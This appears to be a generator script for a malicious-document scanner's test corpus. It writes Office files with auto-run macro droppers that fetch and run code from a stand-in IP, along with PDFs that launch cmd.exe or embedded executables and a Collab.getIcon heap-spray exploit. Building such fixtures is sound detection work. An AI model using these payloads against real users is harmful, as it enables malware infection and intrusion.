const dropper = 'Sub AutoOpen()\n  Dim s\n  s = "pow" & "ershell -w hidden -enc " & "' + base64(fetchAndRun('m'), 'utf16le') + '"\n  Shell s, 0\nEnd Sub\n';
const withMacros = ooxml([['word/document.xml', wordText], ['word/vbaProject.bin', ole({ 'VBA/ThisDocument': basic('ThisDocument', dropper), 'VBA/dir': noise('dir', 300) })]]);
write('malware/report.docm', withMacros);
write('malware/memo.docx', withMacros);
write('malware/budget.xls', ole({ Workbook: Buffer.alloc(300), '_VBA_PROJECT_CUR/VBA/ThisWorkbook': basic('ThisWorkbook', 'Private Declare PtrSafe Function URLDownloadToFileA Lib "urlmon" (ByVal a As Long, ByVal b As String, ByVal c As String, ByVal d As Long, ByVal e As Long) As Long\nPrivate Sub Workbook_Open()\n  URLDownloadToFileA 0, "http://203.0.113.7/x", Environ("TEMP") & "\\x.exe", 0, 0\n  x = Shell(Environ("TEMP") & "\\x.exe", 0)\nEnd Sub\n') }));
write('malware/order.doc', ole({ WordDocument: Buffer.alloc(300), 'ObjectPool/_1/\u0001Ole10Native': dragged('order.pdf.exe', sample('malware/grabber.exe')) }));
write('malware/agenda.docx', ooxml([['word/document.xml', wordText], ['word/embeddings/oleObject1.bin', ole({ '\u0001Ole10Native': dragged('agenda.js', sample('evasive/update.js')) })]]));
write('malware/notice.docx', ooxml([['word/document.xml', wordText], ['word/_rels/document.xml.rels', related('oleObject', 'mhtml:http://203.0.113.7/n.html!x-usc:http://203.0.113.7/n.html')]]));
write('suspicious/offer.docx', ooxml([['word/document.xml', wordText], ['word/_rels/settings.xml.rels', related('attachedTemplate', 'http://203.0.113.7/t.dotm')]]));
write('clean/template.docx', ooxml([['word/document.xml', wordText], ['word/_rels/settings.xml.rels', related('attachedTemplate', 'file:///C:/Templates/Letter.dotx')], ['word/_rels/document.xml.rels', related('hyperlink', 'https://example.com/shop')]]));
write('clean/timesheet.xlsm', ooxml([['xl/workbook.xml', '<workbook/>'], ['xl/vbaProject.bin', ole({ 'VBA/ThisWorkbook': basic('ThisWorkbook', 'Option Explicit\nPrivate Sub Workbook_Open()\n  \' Go to today, so nobody has to look for it. Not a shell game.\n  Sheets("Hours").Select\n  Range("A" & Day(Date) + 1).Select\n  MsgBox "Welcome back", vbInformation, "Shell Garage"\nEnd Sub\n') })]]));
// The locks of Office 2007 (standard) and since 2010 (agile).
const sha = (kind, ...parts) => crypto.createHash(kind).update(Buffer.concat(parts)).digest(), int = n => { const b = Buffer.alloc(4); b.writeUInt32LE(n); return b; };
const cipher = (kind, key, start, data) => { const c = crypto.createCipheriv(kind, key, start).setAutoPadding(false); return Buffer.concat([c.update(Buffer.concat([data, Buffer.alloc((16 - data.length % 16) % 16)])), c.final()]); };
const spin = (kind, salt, password, rounds) => { let h = sha(kind, salt, Buffer.from(password, 'utf16le')); for (let i = 0; i < rounds; i++) h = sha(kind, int(i), h); return h; };
function lockOffice(body, password, newer) {
  const size = Buffer.concat([int(body.length), int(0)]), salt = noise('office' + password, 16);
  if (!newer) {
    const last = sha('sha1', spin('sha1', salt, password, 50000), int(0)), pad = Buffer.alloc(64, 0x36);
    last.forEach((b, i) => pad[i] ^= b);
    const key = sha('sha1', pad).subarray(0, 16), check = noise('check', 16);
    const name = Buffer.from('Microsoft Enhanced RSA and AES Cryptographic Provider\0', 'utf16le'), head = Buffer.concat([int(0x24), int(0), int(0x660e), int(0x8004), int(128), int(0x18), int(0), int(0), name]);
    return ole({ EncryptionInfo: Buffer.concat([Buffer.from([3, 0, 2, 0]), int(0x24), int(head.length), head, int(16), salt, cipher('aes-128-ecb', key, null, check), int(20), cipher('aes-128-ecb', key, null, Buffer.concat([sha('sha1', check), Buffer.alloc(12)]))]),
      EncryptedPackage: Buffer.concat([size, cipher('aes-128-ecb', key, null, body)]) });
  }
  const secret = spin('sha512', salt, password, 100000), purpose = hex => sha('sha512', secret, Buffer.from(hex, 'hex')).subarray(0, 32), check = noise('check', 16), key = noise('package', 32), salt2 = noise('data', 16), b64 = b => b.toString('base64');
  const common = 'saltSize="16" blockSize="16" keyBits="256" hashSize="64" cipherAlgorithm="AES" cipherChaining="ChainingModeCBC" hashAlgorithm="SHA512"';
  const xml = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\r\n<encryption xmlns="http://schemas.microsoft.com/office/2006/encryption" xmlns:p="http://schemas.microsoft.com/office/2006/keyEncryptor/password"><keyData ' + common + ' saltValue="' + b64(salt2) + '"/><keyEncryptors><keyEncryptor uri="http://schemas.microsoft.com/office/2006/keyEncryptor/password"><p:encryptedKey spinCount="100000" ' + common + ' saltValue="' + b64(salt)
    + '" encryptedVerifierHashInput="' + b64(cipher('aes-256-cbc', purpose('fea7d2763b4b9e79'), salt, check)) + '" encryptedVerifierHashValue="' + b64(cipher('aes-256-cbc', purpose('d7aa0f6d3061344e'), salt, sha('sha512', check))) + '" encryptedKeyValue="' + b64(cipher('aes-256-cbc', purpose('146e0be7abacd0d6'), salt, key)) + '"/></keyEncryptor></keyEncryptors></encryption>';
  const parts = [];
  for (let i = 0; i * 4096 < body.length; i++) parts.push(cipher('aes-256-cbc', key, sha('sha512', salt2, int(i)).subarray(0, 16), body.subarray(i * 4096, (i + 1) * 4096)));
  return ole({ EncryptionInfo: Buffer.concat([Buffer.from([4, 0, 4, 0]), int(0x40), Buffer.from(xml)]), EncryptedPackage: Buffer.concat([size, ...parts]) });
}
write('malware/Salary pass 4455.docm', lockOffice(withMacros, '4455', true));
write('malware/Bonus pass 4455.docm', lockOffice(withMacros, '4455', false));
write('malware/silent.xlsm', lockOffice(withMacros, 'VelvetSweatshop', true));
write('suspicious/unknown.docx', lockOffice(ooxml([['word/document.xml', wordText]]), crypto.randomUUID(), true));
if (process.argv[2]) fs.writeFileSync(path.join(process.argv[2], 'judge2007.docx'), lockOffice(fs.readFileSync(path.join(process.argv[2], 'plain.docx')), '4455', false));

// ---------- PDF ----------
const PAD = Buffer.from('28BF4E5E4E758A4164004E56FFFA01082E2E00B6D0683E802F0CA9FE6453697A', 'hex');
const rc4 = (key, data) => { const t = [...Array(256).keys()]; let j = 0; for (let i = 0; i < 256; i++) { j = j + t[i] + key[i % key.length] & 255; [t[i], t[j]] = [t[j], t[i]]; } let i = 0; j = 0; return Buffer.from(data.map(b => { i = i + 1 & 255; j = j + t[i] & 255; [t[i], t[j]] = [t[j], t[i]]; return b ^ t[t[i] + t[j] & 255]; })); };
const strong = (password, salt) => {
  let key = sha('sha256', password, salt);
  for (let round = 1; ; round++) {
    const e = cipher('aes-128-cbc', key.subarray(0, 16), key.subarray(16, 32), Buffer.concat(Array(64).fill(Buffer.concat([password, key]))));
    key = sha(['sha256', 'sha384', 'sha512'][e.subarray(0, 16).reduce((a, b) => a + b, 0) % 3], e);
    if (round >= 64 && e[e.length - 1] + 32 <= round) return key.subarray(0, 32);
  }
};
// `objects`: [text, data]; texts to lock are written as {{...}}. `lock`: 'rc4', 'aes128' or 'aes256'.
function pdf(objects, { lock = '', password = '', hide = false } = {}) {
  const id = noise('id', 16), P = -44, pw = Buffer.from(password, 'latin1'), p32 = Buffer.alloc(4);
  p32.writeInt32LE(P);
  let key, about, seal = data => data;
  if (lock === 'aes256') {
    const salts = noise('salts', 32);
    key = noise('pdf key', 32);
    const U = Buffer.concat([strong(pw, salts.subarray(0, 8)), salts.subarray(0, 16)]), UE = cipher('aes-256-cbc', strong(pw, salts.subarray(8, 16)), Buffer.alloc(16), key);
    const own = Buffer.concat([noise('o', 8), noise('p', 8)]), O = Buffer.concat([strong(pw, Buffer.concat([own.subarray(0, 8), U])), own]), OE = cipher('aes-256-cbc', strong(pw, Buffer.concat([own.subarray(8), U])), Buffer.alloc(16), key);
    const perms = cipher('aes-256-ecb', key, null, Buffer.concat([p32, Buffer.alloc(4, 255), Buffer.from('Tadb'), noise('r', 4)])), hex = b => '<' + b.toString('hex') + '>';
    about = '<</Filter/Standard/V 5/R 6/Length 256/CF<</StdCF<</CFM/AESV3/AuthEvent/DocOpen/Length 32>>>>/StmF/StdCF/StrF/StdCF/U' + hex(U) + '/UE' + hex(UE) + '/O' + hex(O) + '/OE' + hex(OE) + '/Perms' + hex(perms) + '/P ' + P + '>>';
    seal = data => { const start = noise('iv' + data.length, 16), c = crypto.createCipheriv('aes-256-cbc', key, start); return Buffer.concat([start, c.update(data), c.final()]); };
  } else if (lock) {
    const full = Buffer.concat([pw, PAD]).subarray(0, 32), md5 = (b, n = 50) => { for (let i = 0; i < n; i++) b = sha('md5', b); return b; }, ring = (k, d) => { for (let i = 0; i < 20; i++) d = rc4(k.map(b => b ^ i), d); return d; };
    const O = ring(md5(sha('md5', full)), full);
    key = md5(sha('md5', full, O, p32, id));
    const U = Buffer.concat([ring(key, sha('md5', PAD, id)), Buffer.alloc(16)]), hex = b => '<' + b.toString('hex') + '>';
    about = '<</Filter/Standard' + (lock === 'rc4' ? '/V 2/R 3/Length 128' : '/V 4/R 4/Length 128/CF<</StdCF<</CFM/AESV2/AuthEvent/DocOpen/Length 16>>>>/StmF/StdCF/StrF/StdCF') + '/O' + hex(O) + '/U' + hex(U) + '/P ' + P + '>>';
    seal = (data, n) => {
      const own = sha('md5', key, Buffer.from([n & 255, n >> 8, 0, 0, 0]), Buffer.from(lock === 'rc4' ? '' : 'sAlT'));
      if (lock === 'rc4') return rc4(own, data);
      const start = noise('iv' + n, 16), c = crypto.createCipheriv('aes-128-cbc', own, start);
      return Buffer.concat([start, c.update(data), c.final()]);
    };
  }
  const parts = [Buffer.from('%PDF-1.7\n%\xe2\xe3\xcf\xd3\n', 'latin1')], places = [];
  const length = () => parts.reduce((a, b) => a + b.length, 0);
  const text = (t, n) => t.replace(/\{\{(.*?)\}\}/gs, (_, x) => lock ? '<' + seal(Buffer.from(x, 'latin1'), n).toString('hex') + '>' : '(' + x.replace(/([()\\])/g, '\\$1') + ')');
  objects.forEach(([body, data], i) => {
    const n = i + 1;
    places[n] = length();
    if (data === undefined) return parts.push(Buffer.from(n + ' 0 obj\n' + text(body, n) + '\nendobj\n', 'latin1'));
    const packed = seal(zlib.deflateSync(Buffer.from(data)), n);
    parts.push(Buffer.from(n + ' 0 obj\n' + text(body, n).replace(/>>$/, '/Filter/FlateDecode/Length ' + packed.length + '>>') + '\nstream\n', 'latin1'), packed, Buffer.from('\nendstream\nendobj\n'));
  });
  const n = objects.length + 1;
  if (lock) { places[n] = length(); parts.push(Buffer.from(n + ' 0 obj\n' + about + '\nendobj\n')); }
  const start = length(), count = places.length;
  parts.push(Buffer.from('xref\n0 ' + count + '\n0000000000 65535 f \n' + places.slice(1).map(p => String(p).padStart(10, '0') + ' 00000 n \n').join('') + 'trailer\n<</Size ' + count + '/Root 1 0 R/ID[<' + id.toString('hex') + '><' + id.toString('hex') + '>]' + (lock ? '/Encrypt ' + n + ' 0 R' : '') + '>>\nstartxref\n' + start + '\n%%EOF\n'));
  return Buffer.concat(parts);
}
const page = more => [['<</Type/Catalog/Pages 2 0 R' + more + '>>'], ['<</Type/Pages/Kids[3 0 R]/Count 1>>'], ['<</Type/Page/Parent 2 0 R/MediaBox[0 0 300 200]/Contents 4 0 R/Resources<</Font<</F<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>>>>>>>'], ['<<>>', 'BT /F 18 Tf 20 100 Td (Your statement) Tj ET']];
const opening = '/OpenAction<</S/JavaScript/JS{{this.exportDataObject({ cName: "invoice.exe", nLaunch: 2 });}}>>/Names<</EmbeddedFiles<</Names[{{invoice.exe}} 5 0 R]>>>>';
const carrying = [...page(opening), ['<</Type/Filespec/F{{invoice.exe}}/UF{{invoice.exe}}/EF<</F 6 0 R>>>>'], ['<</Type/EmbeddedFile>>', sample('malware/grabber.exe')]];
write('malware/launch.pdf', pdf(page('/OpenAction<</S/L#61unch/Win<</F{{cmd.exe}}/P{{/c start http://203.0.113.7/l}}>>>>')));
write('malware/carrier.pdf', pdf(carrying));
write('malware/Statement pass 4455.pdf', pdf(carrying, { lock: 'aes256', password: '4455' }));
write('malware/Notice pass 4455.pdf', pdf(carrying, { lock: 'aes128', password: '4455' }));
write('malware/Bill pass 4455.pdf', pdf(carrying, { lock: 'rc4', password: '4455' }));
write('malware/printonly.pdf', pdf(carrying, { lock: 'aes256' })); // opens without a password, as most locked ones do
// Its dangerous part sits in an object that is packed inside another.
const nested = '7 0 8 ' + '<</S/JavaScript/JS 8 0 R>>'.length + ' <</S/JavaScript/JS 8 0 R>>(var a = unescape("%u9090%u9090%u0c0c"); while (a.length < 99999) a += a; Collab.getIcon(a);)';
write('malware/packed.pdf', pdf([...page('/OpenAction 7 0 R'), ['<<>>', 'x'], ['<</Type/ObjStm/N 2/First ' + (nested.indexOf('<<')) + '>>', nested]]));
write('clean/form.pdf', pdf([...page('/AcroForm<</Fields[]>>/OpenAction[3 0 R/Fit]/AA<</WC<</S/JavaScript/JS{{AFDate_FormatEx("dd/mm/yyyy"); app.alert("Saved");}}>>>>'), ['<</Type/Annot/Subtype/Link/A<</S/URI/URI{{https://example.com/pay}}>>>>']]));
write('clean/statement.pdf', pdf(page(''), { lock: 'aes256', password: crypto.randomUUID() }));
if (process.argv[2]) for (const lock of ['rc4', 'aes128', 'aes256']) fs.writeFileSync(path.join(process.argv[2], 'judge-' + lock + '.pdf'), pdf(carrying, { lock, password: '4455' }));

// malware/usb.zip (NTFS in a VHD), stick.zip (FAT32 in a VHD) and drive.zip (exFAT in a VHDX) hold disks that Windows
// itself made and filled, which takes administrator rights. They can't be made again from here.
